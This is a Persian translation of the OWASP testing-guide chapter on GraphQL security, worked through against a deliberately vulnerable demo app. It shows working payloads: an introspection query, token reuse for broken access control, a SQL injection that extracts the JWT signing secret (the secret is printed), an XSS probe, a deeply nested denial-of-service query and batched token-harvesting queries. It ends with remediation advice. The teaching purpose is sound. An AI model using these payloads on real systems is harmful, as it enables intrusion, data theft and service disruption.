# آزمایش GraphQL

*Testing GraphQL*

|شناسه|
|---|
|WSTG-APIT-01|

## خلاصه

GraphQL در APIهای مدرن بسیار محبوب شده است. سادگی و اشیای تو در تو ارائه می‌دهد که توسعه سریع‌تر را آسان می‌کند. گرچه هر فناوری مزایایی دارد، می‌تواند برنامه را در برابر سطح‌های حملهٔ جدیدی قرار دهد. هدف این سناریو ارائهٔ برخی پیکربندی‌های اشتباه رایج و بردارهای حمله روی برنامه‌هایی است که از GraphQL استفاده می‌کنند. برخی بردارها خاص GraphQL هستند (مثل [پرس‌وجوهای درون‌نگری](#%D9%BE%D8%B1%D8%B3%E2%80%8C%D9%88%D8%AC%D9%88%D9%87%D8%A7%DB%8C-%D8%AF%D8%B1%D9%88%D9%86%E2%80%8C%D9%86%DA%AF%D8%B1%DB%8C)) و برخی عمومی APIها هستند (مثل [تزریق SQL](#تزریق-sql)).

مثال‌های این بخش بر اساس یک برنامهٔ GraphQL آسیب‌پذیر به نام [poc-graphql](https://github.com/righettod/poc-graphql) هستند که در یک کانتینر داکر اجرا می‌شود و `localhost:8080/GraphQL` را به‌عنوان نود GraphQL آسیب‌پذیر نگاشت می‌کند.

## اهداف آزمایش

- ارزیابی این‌که یک پیکربندی امن و آمادهٔ تولید مستقر شده است.
- اعتبارسنجی همهٔ فیلدهای ورودی در برابر حملات عمومی.
- مطمئن شدن از این‌که کنترل‌های دسترسی مناسبی اعمال شده‌اند.

## روش انجام آزمایش

آزمایش نودهای GraphQL چندان با آزمایش دیگر فناوری‌های API متفاوت نیست. مراحل زیر را در نظر بگیرید:

### پرس‌وجوهای درون‌نگری

پرس‌وجوهای درون‌نگری روشی هستند که GraphQL با آن اجازه می‌دهد بپرسید چه پرس‌وجوهایی پشتیبانی می‌شوند، چه انواع داده‌ای در دسترس‌اند، و جزئیات بسیار دیگری که هنگام نزدیک شدن به آزمایش یک استقرار GraphQL نیاز خواهید داشت.

[وب‌سایت GraphQL درون‌نگری را شرح می‌دهد](https://graphql.org/learn/introspection/):

> «اغلب مفید است که از یک اسکیمای GraphQL دربارهٔ این‌که چه پرس‌وجوهایی را پشتیبانی می‌کند بپرسید. GraphQL اجازه می‌دهد این کار را با استفاده از سیستم درون‌نگری انجام دهیم!»

دو راه برای استخراج این اطلاعات و مصور کردن خروجی وجود دارد، به شرح زیر.

#### استفاده از درون‌نگری بومی GraphQL

ساده‌ترین راه، ارسال یک درخواست HTTP (با استفاده از یک پروکسی شخصی) با Payload زیر است که از مقاله‌ای در [Medium](https://medium.com/@the.bilal.rizwan/graphql-common-vulnerabilities-how-to-exploit-them-464f9fdce696) گرفته شده است:

```graphql
query IntrospectionQuery {
  __schema {
    queryType {
      name
    }
    mutationType {
      name
    }
    subscriptionType {
      name
    }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args {
        ...InputValue
      }
    }
  }
}
fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      ...InputValue
    }
    type {
      ...TypeRef
    }
    isDeprecated
    deprecationReason
  }
  inputFields {
    ...InputValue
  }
  interfaces {
    ...TypeRef
  }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes {
    ...TypeRef
  }
}
fragment InputValue on __InputValue {
  name
  description
  type {
    ...TypeRef
  }
  defaultValue
}
fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
              }
            }
          }
        }
      }
    }
  }
}
```

نتیجه معمولاً بسیار طولانی خواهد بود (و از این رو اینجا کوتاه شده است)، و شامل کل اسکیمای استقرار GraphQL خواهد بود.

پاسخ:

```json
{
  "data": {
    "__schema": {
      "queryType": {
        "name": "Query"
      },
      "mutationType": {
        "name": "Mutation"
      },
      "subscriptionType": {
        "name": "Subscription"
      },
      "types": [
        {
          "kind": "ENUM",
          "name": "__TypeKind",
          "description": "An enum describing what kind of type a given __Type is",
          "fields": null,
          "inputFields": null,
          "interfaces": null,
          "enumValues": [
            {
              "name": "SCALAR",
              "description": "Indicates this type is a scalar.",
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "OBJECT",
              "description": "Indicates this type is an object. `fields` and `interfaces` are valid fields.",
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "INTERFACE",
              "description": "Indicates this type is an interface. `fields` and `possibleTypes` are valid fields.",
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "UNION",
              "description": "Indicates this type is a union. `possibleTypes` is a valid field.",
              "isDeprecated": false,
              "deprecationReason": null
            },
          ],
          "possibleTypes": null
        }
      ]
    }
  }
}
```

ابزاری مثل [GraphQL Voyager](https://apis.guru/graphql-voyager/) را می‌توان برای درک بهتر نقطهٔ پایانی GraphQL به کار برد:

![GraphQL Voyager](images/Voyager.png)\
*شکل 12.1-1: GraphQL Voyager*

این ابزار نمایشی از نمودار رابطه-موجودیت (ERD) از اسکیمای GraphQL می‌سازد و اجازه می‌دهد نگاه بهتری به بخش‌های در حال حرکت سیستمی که آزمایش می‌کنید داشته باشید. استخراج اطلاعات از نقشه به شما اجازه می‌دهد ببینید می‌توانید مثلاً جدول Dog را پرس‌وجو کنید. همچنین نشان می‌دهد یک Dog چه ویژگی‌هایی دارد:

- ID
- name
- veterinary (ID)

یک نقطه ضعف در استفاده از این روش وجود دارد: GraphQL Voyager همهٔ چیزهایی را که می‌توان با GraphQL انجام داد نمایش نمی‌دهد. مثلاً، جهش‌های (Mutation) در دسترس در نقشهٔ بالا فهرست نشده‌اند. راهبرد بهتر این است که هم از Voyager و هم از یکی از روش‌های فهرست‌شده در زیر استفاده کنید.

#### استفاده از GraphiQL

[GraphiQL](https://github.com/graphql/graphiql) یک IDE مبتنی بر وب برای GraphQL است. بخشی از پروژهٔ GraphQL است و عمدتاً برای اهداف دیباگ یا توسعه استفاده می‌شود. بهترین شیوه این است که اجازه ندهید کاربران در استقرارهای تولید به آن دسترسی داشته باشند. اگر در حال آزمایش یک محیط استیجینگ باشید، ممکن است به آن دسترسی داشته باشید و در نتیجه هنگام کار با پرس‌وجوهای درون‌نگری کمی زمان صرفه‌جویی کنید (گرچه، البته، می‌توانید در رابط GraphiQL از درون‌نگری استفاده کنید).

GraphiQL بخشی مستندات دارد که از داده‌های اسکیما برای ساخت سندی از نمونهٔ GraphQL در حال استفاده استفاده می‌کند. این سند شامل انواع داده، جهش‌ها و اساساً هر تکه اطلاعاتی است که می‌توان با درون‌نگری استخراج کرد.

#### استفاده از GraphQL Playground

[GraphQL Playground](https://github.com/graphql/graphql-playground) یک کلاینت GraphQL است. می‌توان از آن برای آزمایش پرس‌وجوهای مختلف، و همچنین تقسیم IDEهای GraphQL به Playgroundهای مختلف و گروه‌بندی آن‌ها بر اساس تم یا با دادن نام به آن‌ها استفاده کرد. دقیقاً مثل GraphiQL، Playground می‌تواند بدون نیاز به ارسال دستی پرس‌وجوهای درون‌نگری و پردازش پاسخ‌ها، مستندات برایتان بسازد. مزیت بزرگ دیگری دارد: نیازی ندارد رابط GraphiQL در دسترس باشد. می‌توانید ابزار را از طریق یک URL به نود GraphQL هدایت کنید، یا به‌صورت محلی با یک فایل داده استفاده کنید. GraphQL Playground را می‌توان مستقیماً برای آزمایش آسیب‌پذیری‌ها به کار برد، پس نیازی نیست برای ارسال درخواست‌های HTTP از یک پروکسی شخصی استفاده کنید. یعنی می‌توانید از این ابزار برای تعامل و ارزیابی سادهٔ GraphQL استفاده کنید. برای Payloadهای پیشرفته‌تر، از یک پروکسی شخصی استفاده کنید.

توجه کنید که در برخی موارد، باید هدرهای HTTP را در پایین تنظیم کنید تا شناسهٔ نشست یا سازوکار دیگر احراز هویت را شامل شود. این همچنان اجازه می‌دهد چند «IDE» با دسترسی‌های مختلف بسازید تا تأیید کنید آیا واقعاً مشکلات مجوزدهی وجود دارد یا نه.

![Playground1](images/Playground1.png)\
*شکل 12.1-2: مستندات سطح بالای API در GraphQL Playground*

![Playground2](images/Playground2.png)\
*شکل 12.1-3: اسکیمای API در GraphQL Playground*

حتی می‌توانید اسکیماها را دانلود کنید تا در Voyager استفاده کنید.

#### نتیجه‌گیری درون‌نگری

درون‌نگری ابزار مفیدی است که به کاربران اجازه می‌دهد اطلاعات بیشتری دربارهٔ استقرار GraphQL به دست آورند. اما این همچنین به کاربران مخرب اجازه می‌دهد به همان اطلاعات دسترسی پیدا کنند. بهترین شیوه محدود کردن دسترسی به پرس‌وجوهای درون‌نگری است، چون برخی ابزارها یا درخواست‌ها ممکن است شکست بخورند اگر این قابلیت کاملاً غیرفعال شود. چون GraphQL معمولاً به APIهای بک‌اند سیستم پل می‌زند، بهتر است کنترل دسترسی سخت‌گیرانه اعمال شود.

### مجوزدهی

درون‌نگری اولین جایی است که باید به‌دنبال مشکلات مجوزدهی بگردید. همان‌طور که اشاره شد، دسترسی به درون‌نگری باید محدود شود چون اجازهٔ استخراج داده و جمع‌آوری داده را می‌دهد. وقتی آزمایش‌کننده به اسکیما و دانش اطلاعات حساسی که باید استخراج شود دسترسی پیدا کرد، آن‌گاه باید پرس‌وجوهایی بفرستد که به دلیل دسترسی ناکافی مسدود نخواهند شد. GraphQL به‌صورت پیش‌فرض دسترسی‌ها را اعمال نمی‌کند، پس بر عهدهٔ برنامه است که اعمال مجوزدهی را انجام دهد.

در مثال‌های قبلی، خروجی پرس‌وجوی درون‌نگری نشان می‌دهد پرس‌وجویی به نام `auth` وجود دارد. این به نظر جای خوبی برای استخراج اطلاعات حساسی مثل توکن‌های API، رمزهای عبور و غیره است.

![پرس‌وجوی احراز هویت GraphQL](images/auth1.png)\
*شکل 12.1-4: API پرس‌وجوی احراز هویت GraphQL*

آزمایش پیاده‌سازی مجوزدهی از استقراری به استقرار دیگر متفاوت است، چون هر اسکیما اطلاعات حساس متفاوتی خواهد داشت و در نتیجه اهداف متفاوتی برای تمرکز خواهد داشت.

در این مثال آسیب‌پذیر، هر کاربر (حتی احرازنشده) می‌تواند به توکن‌های احراز هویت همهٔ دامپزشکان فهرست‌شده در پایگاه داده دسترسی پیدا کند. این توکن‌ها را می‌توان برای انجام اقدامات اضافه‌ای که اسکیما اجازه می‌دهد به کار برد، مثل مرتبط یا جدا کردن یک سگ از هر دامپزشک مشخص‌شده با استفاده از جهش‌ها، حتی اگر در درخواست توکن احراز هویت منطبقی برای دامپزشک وجود نداشته باشد.

در ادامه مثالی آمده است که در آن آزمایش‌کننده با توکن استخراج‌شده‌ای که مال خودش نیست، به‌عنوان دامپزشک «Benoit» اقدامی انجام می‌دهد:

```graphql
query brokenAccessControl {
  myInfo(accessToken:"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJhdWQiOiJwb2MiLCJzdWIiOiJKdWxpZW4iLCJpc3MiOiJBdXRoU3lzdGVtIiwiZXhwIjoxNjAzMjkxMDE2fQ.r3r0hRX_t7YLiZ2c2NronQ0eJp8fSs-sOUpLyK844ew", veterinaryId: 2){
    id, name, dogs {
      name
    }
  }
}
```

و پاسخ:

```json
{
  "data": {
    "myInfo": {
      "id": 2,
      "name": "Benoit",
      "dogs": [
        {
          "name": "Babou"
        },
        {
          "name": "Baboune"
        },
        {
          "name": "Babylon"
        },
        {
          "name": "..."
        }
      ]
    }
  }
}
```

همهٔ سگ‌های فهرست متعلق به Benoit هستند، نه به مالک توکن احراز هویت. وقتی اعمال مجوزدهی مناسب پیاده نشده باشد، انجام این نوع اقدام ممکن است.

### تزریق

GraphQL پیاده‌سازی لایهٔ API یک برنامه است و به‌عنوان چنین، معمولاً درخواست‌ها را مستقیماً به یک API بک‌اند یا پایگاه داده فوروارد می‌کند. این به شما اجازه می‌دهد از هر آسیب‌پذیری زیربنایی مثل تزریق SQL، تزریق فرمان، اسکریپت‌نویسی بین‌سایتی و غیره استفاده کنید. استفاده از GraphQL فقط نقطهٔ ورود Payload مخرب را تغییر می‌دهد.

می‌توانید برای گرفتن ایده به سناریوهای دیگر درون راهنمای آزمایش OWASP مراجعه کنید.

GraphQL همچنین اسکالرهایی دارد که معمولاً برای انواع دادهٔ سفارشی‌ای استفاده می‌شوند که انواع دادهٔ بومی ندارند، مثل DateTime. این انواع داده اعتبارسنجی آماده‌ای ندارند و آن‌ها را کاندیدهای خوبی برای آزمایش می‌کند.

#### تزریق SQL

برنامهٔ مثال به‌صورت طراحی آسیب‌پذیر است در پرس‌وجوی `dogs(namePrefix: String, limit: Int = 500): [Dog!]`، چون پارامتر `namePrefix` در پرس‌وجوی SQL به‌هم چسبانده شده است. به‌هم چسباندن ورودی کاربر یک بدشیوهٔ رایج برنامه‌هاست که می‌تواند آن‌ها را در برابر تزریق SQL قرار دهد.

پرس‌وجوی زیر اطلاعات را از جدول `CONFIG` درون پایگاه داده استخراج می‌کند:

```graphql
query sqli {
  dogs(namePrefix: "ab%' UNION ALL SELECT 50 AS ID, C.CFGVALUE AS NAME, NULL AS VETERINARY_ID FROM CONFIG C LIMIT ? -- ", limit: 1000) {
    id
    name
  }
}
```

پاسخ این پرس‌وجو این است:

```json
{
  "data": {
    "dogs": [
      {
        "id": 1,
        "name": "Abi"
      },
      {
        "id": 2,
        "name": "Abime"
      },
      {
        "id": 3,
        "name": "..."
      },
      {
        "id": 50,
        "name": "$Nf!S?(.}DtV2~:Txw6:?;D!M+Z34^"
      }
    ]
  }
}
```

این پرس‌وجو رازی را در خود دارد که JWTها را در برنامهٔ مثال امضا می‌کند، که اطلاعات بسیار حساسی است.

برای دانستن این‌که در یک برنامهٔ خاص به‌دنبال چه چیزی باید بگردید، مفید خواهد بود که دربارهٔ این‌که برنامه چطور ساخته شده و جدول‌های پایگاه داده چطور سازمان یافته‌اند اطلاعات جمع کنید. همچنین می‌توانید از ابزارهایی مثل `sqlmap` برای پیدا کردن مسیرهای تزریق و حتی خودکار کردن استخراج داده از پایگاه داده استفاده کنید.

#### اسکریپت‌نویسی بین‌سایتی (XSS)

اسکریپت‌نویسی بین‌سایتی وقتی رخ می‌دهد که مهاجم کد اجرایی‌ای تزریق کند که بعداً توسط مرورگر اجرا شود. دربارهٔ آزمایش‌های XSS در فصل [اعتبارسنجی ورودی](../07-Input_Validation_Testing/README.md) بیاموزید. ممکن است برای XSS بازتابی با Payloadای از [آزمایش اسکریپت‌نویسی بین‌سایتی بازتابی](../07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting.md) آزمایش کنید.

در این مثال، خطاها ممکن است ورودی را بازتاب دهند و باعث رخ دادن XSS شوند.

Payload:

```graphql
query xss  {
  myInfo(veterinaryId:"<script>alert('1')</script>" ,accessToken:"<script>alert('1')</script>") {
    id
    name
  }
}
```

پاسخ:

```json
{
  "data": null,
  "errors": [
    {
      "message": "Validation error of type WrongType: argument 'veterinaryId' with value 'StringValue{value='<script>alert('1')</script>'}' is not a valid 'Int' @ 'myInfo'",
      "locations": [
        {
          "line": 2,
          "column": 10,
          "sourceName": null
        }
      ],
      "description": "argument 'veterinaryId' with value 'StringValue{value='<script>alert('1')</script>'}' is not a valid 'Int'",
      "validationErrorType": "WrongType",
      "queryPath": [
        "myInfo"
      ],
      "errorType": "ValidationError",
      "extensions": null,
      "path": null
    }
  ]
}
```

### پرس‌وجوهای انکار سرویس (DoS)

GraphQL رابط بسیار ساده‌ای را در اختیار توسعه‌دهندگان می‌گذارد تا از پرس‌وجوهای تو در تو و اشیای تو در تو استفاده کنند. این توانایی را می‌توان به‌شیوه‌ای مخرب هم به کار برد، با فراخوانی یک پرس‌وجوی تو در توی عمیق مشابه یک تابع بازگشتی و ایجاد انکار سرویس با مصرف CPU، حافظه یا دیگر منابع محاسباتی.

با نگاهی به _شکل 12.1-1_، می‌توانید ببینید ممکن است حلقه‌ای بسازید که در آن یک شیء Dog شامل یک شیء Veterinary است. ممکن است مقدار بی‌نهایتی از اشیای تو در تو وجود داشته باشد.

این اجازهٔ یک پرس‌وجوی عمیق را می‌دهد که بالقوه می‌تواند برنامه را بیش‌بار کند:

```graphql
query dos {
  allDogs(onlyFree: false, limit: 1000000) {
    id
    name
    veterinary {
      id
      name
      dogs {
        id
        name
        veterinary {
          id
          name
          dogs {
            id
            name
            veterinary {
              id
              name
              dogs {
                id
                name
                veterinary {
                  id
                  name
                  dogs {
                    id
                    name
                    veterinary {
                      id
                      name
                      dogs {
                        id
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
```

چند اقدام امنیتی وجود دارد که می‌توانند برای جلوگیری از این نوع پرس‌وجوها پیاده شوند و در بخش [اصلاح](#اصلاح) فهرست شده‌اند. پرس‌وجوهای سوءاستفاده‌کننده می‌توانند مشکلاتی مثل DoS برای استقرارهای GraphQL ایجاد کنند و باید در آزمایش شامل شوند.

### حملات بچینگ

GraphQL از بچینگ چند پرس‌وجو در یک درخواست واحد پشتیبانی می‌کند. این به کاربران اجازه می‌دهد چند شیء یا چند نمونهٔ شیء را به‌صورت کارآمد درخواست کنند. اما، مهاجم می‌تواند از این قابلیت برای انجام یک حملهٔ بچینگ استفاده کند. ارسال بیش از یک پرس‌وجو در یک درخواست شبیه زیر است:

```graphql
[
  {
    query: < query 0 >,
    variables: < variables for query 0 >,
  },
  {
    query: < query 1 >,
    variables: < variables for query 1 >,
  },
  {
    query: < query n >
    variables: < variables for query n >,
  }
]
```

در برنامهٔ مثال، یک درخواست واحد می‌تواند برای استخراج همهٔ نام‌های دامپزشکان با استفاده از شناسهٔ قابل حدس (یک عدد صحیح افزایشی) ارسال شود. مهاجم بعد می‌تواند از نام‌ها برای گرفتن توکن‌های دسترسی استفاده کند. به‌جای انجام در بسیاری از درخواست‌ها ـ که ممکن است توسط یک اقدام امنیتی شبکه مثل فایروال برنامه وب یا محدودکنندهٔ نرخ مثل Nginx مسدود شوند ـ این درخواست‌ها ممکن است بچ شوند. یعنی فقط چند درخواست وجود خواهد داشت، که ممکن است اجازهٔ نیروی بی‌رحم کارآمد بدون شناسایی را بدهد. در ادامه یک پرس‌وجوی مثال آمده است:

```graphql
query {
  Veterinary(id: "1") {
    name
  }
  second:Veterinary(id: "2") {
    name
  }
  third:Veterinary(id: "3") {
    name
  }
}
```

این نام دامپزشکان را در اختیار مهاجم می‌گذارد و، همان‌طور که قبلاً نشان داده شد، نام‌ها می‌توانند برای بچ کردن چند پرس‌وجوی درخواست‌کنندهٔ توکن‌های احراز هویت آن دامپزشکان استفاده شوند. مثلاً:

```graphql
query {
  auth(veterinaryName: "Julien")
  second: auth(veterinaryName:"Benoit")
}
```

حملات بچینگ می‌توانند برای دور زدن بسیاری از اقدامات امنیتی اعمال‌شده روی وب‌سایت‌ها استفاده شوند. همچنین می‌توانند برای شمارش اشیا و تلاش برای نیروی بی‌رحم احراز هویت چندعاملی یا دیگر اطلاعات حساس به کار روند.

### پیام خطای جزئی

GraphQL ممکن است هنگام اجرا با خطاهای غیرمنتظره مواجه شود. وقتی چنین خطایی رخ می‌دهد، سرور ممکن است یک پاسخ خطا بفرستد که جزئیات خطای داخلی یا پیکربندی‌ها یا دادهٔ برنامه را فاش کند. این به کاربر مخرب اجازه می‌دهد اطلاعات بیشتری دربارهٔ برنامه به دست آورد. به‌عنوان بخشی از آزمایش، پیام‌های خطا باید با ارسال دادهٔ غیرمنتظره بررسی شوند؛ فرایندی که فازینگ نامیده می‌شود. پاسخ‌ها باید برای اطلاعات بالقوه حساسی که ممکن است با این تکنیک فاش شوند، جست‌وجو شوند.

### افشای API زیربنایی

GraphQL فناوری نسبتاً جدیدی است، و برخی برنامه‌ها در حال گذار از APIهای قدیمی به GraphQL هستند. در بسیاری از موارد، GraphQL به‌عنوان یک API استاندارد مستقر می‌شود که درخواست‌ها (ارسال‌شده با نحو GraphQL) را به یک API زیربنایی ترجمه می‌کند، و همچنین پاسخ‌ها را. اگر درخواست‌ها به API زیربنایی به‌درستی برای مجوزدهی بررسی نشوند، می‌تواند به افزایش سطح دسترسی احتمالی منجر شود.

مثلاً، درخواستی حاوی پارامتر `id=1/delete` ممکن است به‌صورت `/api/users/1/delete` تفسیر شود. این می‌تواند به دست‌کاری منابع دیگر متعلق به `user=1` گسترش یابد. همچنین ممکن است درخواست طوری تفسیر شود که مجوز داده‌شده به نود GraphQL را دارد، به‌جای درخواست‌کنندهٔ واقعی.

آزمایش‌کننده باید تلاش کند به روش‌های API زیربنایی دسترسی پیدا کند، چون ممکن است افزایش سطح دسترسی ممکن باشد.

## اصلاح

- دسترسی به پرس‌وجوهای درون‌نگری را محدود کنید.
- اعتبارسنجی ورودی را پیاده کنید.
  - GraphQL راه بومی‌ای برای اعتبارسنجی ورودی ندارد، اما یک پروژهٔ متن‌باز به نام ["graphql-constraint-directive"](https://github.com/confuser/graphql-constraint-directive) وجود دارد که اجازه می‌دهد اعتبارسنجی ورودی به‌عنوان بخشی از تعریف اسکیما انجام شود.
  - اعتبارسنجی ورودی به‌تنهایی مفید است، اما راه‌حل کاملی نیست و اقدامات اضافه‌ای باید برای کاهش حملات تزریق انجام شود.
- اقدامات امنیتی برای جلوگیری از پرس‌وجوهای سوءاستفاده‌کننده را پیاده کنید.
  - تایم‌اوت‌ها: مقدار زمانی را که یک پرس‌وجو اجازه دارد اجرا شود محدود کنید.
  - حداکثر عمق پرس‌وجو: عمق پرس‌وجوهای مجاز را محدود کنید، که ممکن است مانع پرس‌وجوهایی شود که بیش از حد عمیق‌اند و از منابع سوءاستفاده می‌کنند.
  - حداکثر پیچیدگی پرس‌وجو را تعیین کنید: پیچیدگی پرس‌وجوها را محدود کنید تا سوءاستفاده از منابع GraphQL کاهش یابد.
  - از محدودسازی مبتنی بر زمان سرور استفاده کنید: مقدار زمان سروری را که کاربر می‌تواند مصرف کند محدود کنید.
  - از محدودسازی مبتنی بر پیچیدگی پرس‌وجو استفاده کنید: کل پیچیدگی پرس‌وجوهایی را که کاربر می‌تواند مصرف کند محدود کنید.
- پیام‌های خطای عمومی بفرستید: از پیام‌های خطای عمومی‌ای استفاده کنید که جزئیات استقرار را فاش نمی‌کنند.
- حملات بچینگ را کاهش دهید:
  - محدودسازی نرخ درخواست شیء را در کد اضافه کنید.
  - بچینگ اشیای حساس را جلوگیری کنید.
  - تعداد پرس‌وجوهایی را که می‌توانند هم‌زمان اجرا شوند محدود کنید.

برای اطلاعات بیشتر دربارهٔ اصلاح ضعف‌های GraphQL، به [برگه تقلب GraphQL](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html) مراجعه کنید.

## ابزارها

- [GraphQL Playground](https://github.com/prisma-labs/graphql-playground)
- [GraphQL Voyager](https://apis.guru/graphql-voyager/)
- [sqlmap](https://github.com/sqlmapproject/sqlmap)
- [InQL (Burp Extension)](https://portswigger.net/bappstore/296e9a0730384be4b2fffef7b4e19b1f)
- [GraphQL Raider (Burp Extension)](https://portswigger.net/bappstore/4841f0d78a554ca381c65b26d48207e6)
- [GraphQL (Add-on for OWASP ZAP)](https://www.zaproxy.org/blog/2020-08-28-introducing-the-graphql-add-on-for-zap/)

## منابع

- [poc-graphql](https://github.com/righettod/poc-graphql)
- [GraphQL Official Site](https://graphql.org/learn/)
- [Howtographql - Security](https://www.howtographql.com/advanced/4-security/)
- [GraphQL Constraint Directive](https://github.com/confuser/graphql-constraint-directive)
- [آزمایش سمت کاربر](../11-Client-side_Testing/README.md) (آسیب‌پذیری‌های XSS و دیگر آسیب‌پذیری‌ها)
- [5 Common GraphQL Security Vulnerabilities](https://carvesystems.com/news/the-5-most-common-graphql-security-vulnerabilities/)
- [GraphQL common vulnerabilities and how to exploit them](https://medium.com/@the.bilal.rizwan/graphql-common-vulnerabilities-how-to-exploit-them-464f9fdce696)
- [GraphQL CS](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html)
